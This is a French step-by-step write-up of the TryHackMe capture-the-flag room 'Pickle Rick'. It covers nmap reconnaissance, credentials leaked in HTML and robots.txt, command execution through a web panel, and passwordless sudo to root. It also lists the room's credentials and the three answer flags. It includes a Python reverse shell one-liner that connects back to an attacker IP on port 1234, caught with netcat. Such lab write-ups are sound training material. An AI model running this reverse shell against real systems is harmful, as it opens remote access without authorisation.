# Pickle Rick — Writeup (TryHackMe)

Documentation pas à pas de la résolution de la room **Pickle Rick** sur **TryHackMe**, avec pour objectif de retrouver les **3 ingrédients secrets** de Rick.
<img width="447" height="447" alt="image" src="https://github.com/user-attachments/assets/4477844b-1616-4e5c-b90e-c3f288c5a580" />

## Informations générales

- **Cible** : `10.130.136.106` (*Rick is sup4r cool*)
- **OS** : Ubuntu Linux (`Apache/2.4.41`, `OpenSSH 8.2p1`)
- **Identifiants trouvés** : `R1ckRul3s` / `Wubbalubbadubdub`
- **Ingrédients récupérés** :
  1. `mr. meeseek hair`
  2. `1 jerry tear`
  3. `fleeb juice`

---

## 1. Reconnaissance — Scan Nmap & Inspection HTML

On commence par un scan complet des ports avec détection de services, OS et scripts par défaut :

```bash
sudo nmap -sV -p- -A -sC 10.130.136.106
```

Ports ouverts :
- **`22/tcp`** : `ssh` — `OpenSSH 8.2p1 Ubuntu 4ubuntu0.11`
- **`80/tcp`** : `http` — `Apache httpd 2.4.41 (Ubuntu)` (titre : `Rick is sup4r cool`)

![Scan Nmap complet sur 10.130.136.106](Capture%20d%27%C3%A9cran%202026-11-29%20143646.png)

En inspectant le code source HTML de `http://10.130.136.106`, on découvre un commentaire contenant un nom d'utilisateur :

```html
<!--Note to self, remember username! Username: R1ckRul3s-->
```

![Inspection du code HTML révélant le username R1ckRul3s](Capture%20d%27%C3%A9cran%202026-11-29%20143857.png)

---

## 2. Énumération web — `http-enum` & `robots.txt`

On lance le script Nmap `http-enum` sur le port 80 :

```bash
sudo nmap --script=http-enum -p 80 10.130.136.106
```

Deux chemins intéressants ressortent : `/login.php` et `/robots.txt`.

![Résultat du script nmap http-enum sur le port 80](Capture%20d%27%C3%A9cran%202026-11-29%20144310.png)

La lecture de `http://10.130.136.106/robots.txt` révèle une chaîne qui ressemble à un mot de passe : `Wubbalubbadubdub`.

![Contenu de robots.txt](Capture%20d%27%C3%A9cran%202026-11-29%20144336.png)

---

## 3. Accès au portail et 1er ingrédient

On se connecte sur `http://10.130.136.106/login.php` avec :
- **Username** : `R1ckRul3s`
- **Password** : `Wubbalubbadubdub`

![Page de connexion /login.php](Capture%20d%27%C3%A9cran%202026-11-29%20144615.png)

L'authentification redirige vers `http://10.130.136.106/portal.php`, qui propose un **Command Panel**.

![Accès au Command Panel sur /portal.php](Capture%20d%27%C3%A9cran%202026-11-29%20144641.png)

En exécutant `ls`, on liste les fichiers du répertoire web, notamment `Sup3rS3cretPickl3Ingred.txt` et `clue.txt` :

![Sortie de ls dans le Command Panel](Capture%20d%27%C3%A9cran%202026-11-29%20144713.png)

On accède directement à `http://10.130.136.106/Sup3rS3cretPickl3Ingred.txt` dans le navigateur pour lire le **1er ingrédient** : `mr. meeseek hair`.

![Lecture du premier ingrédient dans Sup3rS3cretPickl3Ingred.txt](Capture%20d%27%C3%A9cran%202026-11-29%20144854.png)

---

## 4. Énumération locale et Reverse Shell

Depuis le Command Panel, on vérifie l'utilisateur courant (`whoami`), les dossiers dans `/home` (`ls /home`) et la présence de Python 3 (`which python3`) :

- `whoami` → `www-data`
- `ls /home` → `rick`, `ubuntu`
- `which python3` → `/usr/bin/python3`

![Vérification de l'utilisateur courant avec whoami](Capture%20d%27%C3%A9cran%202026-11-29%20150249.png)

![Listing du dossier /home](Capture%20d%27%C3%A9cran%202026-11-29%20150534.png)

![Vérification du chemin de python3](Capture%20d%27%C3%A9cran%202026-11-29%20160651.png)

On génère ensuite un reverse shell Python 3 via `revshells.com` (`RHOST="192.168.137.91"`, `RPORT=1234`) :

```bash
export RHOST="192.168.137.91";export RPORT=1234;python3 -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("sh")'
```

![Génération du reverse shell Python3 sur revshells.com](Capture%20d%27%C3%A9cran%202026-11-29%20162047.png)

On exécute le payload dans le *Command Panel* après avoir lancé `nc -lvnp 1234` sur notre machine :

![Exécution du payload de reverse shell dans /portal.php](Capture%20d%27%C3%A9cran%202026-11-29%20162103.png)

![Connexion reverse shell reçue via Netcat](Capture%20d%27%C3%A9cran%202026-11-29%20162130.png)

---

## 5. 2e ingrédient (`/home/rick`)

Dans le shell obtenu, on se rend dans `/home/rick` et on lit le fichier `second ingredients` :

```bash
cd /home/rick
cat second\ ingredients
```

On obtient le **2e ingrédient** : `1 jerry tear`.

![Lecture du deuxième ingrédient dans /home/rick/second ingredients](Capture%20d%27%C3%A9cran%202026-11-29%20165604.png)

---

## 6. Élévation de privilèges (`root`) et 3e ingrédient

On vérifie les privilèges `sudo` de `www-data` avec `sudo -l` :

```text
User www-data may run the following commands on ip-10-130-136-106:
    (ALL) NOPASSWD: ALL
```

`www-data` peut exécuter toutes les commandes en tant que `root` sans mot de passe. On lance `sudo bash` pour passer `root` :

![Vérification sudo -l et passage root avec sudo bash](Capture%20d%27%C3%A9cran%202026-11-29%20165958.png)

On accède ensuite à `/root` pour lire le fichier `3rd.txt` :

```bash
cd /root
cat 3rd.txt
```

On récupère le **3e ingrédient** : `fleeb juice`.

![Lecture du troisième ingrédient dans /root/3rd.txt](Capture%20d%27%C3%A9cran%202026-11-29%20170316.png)
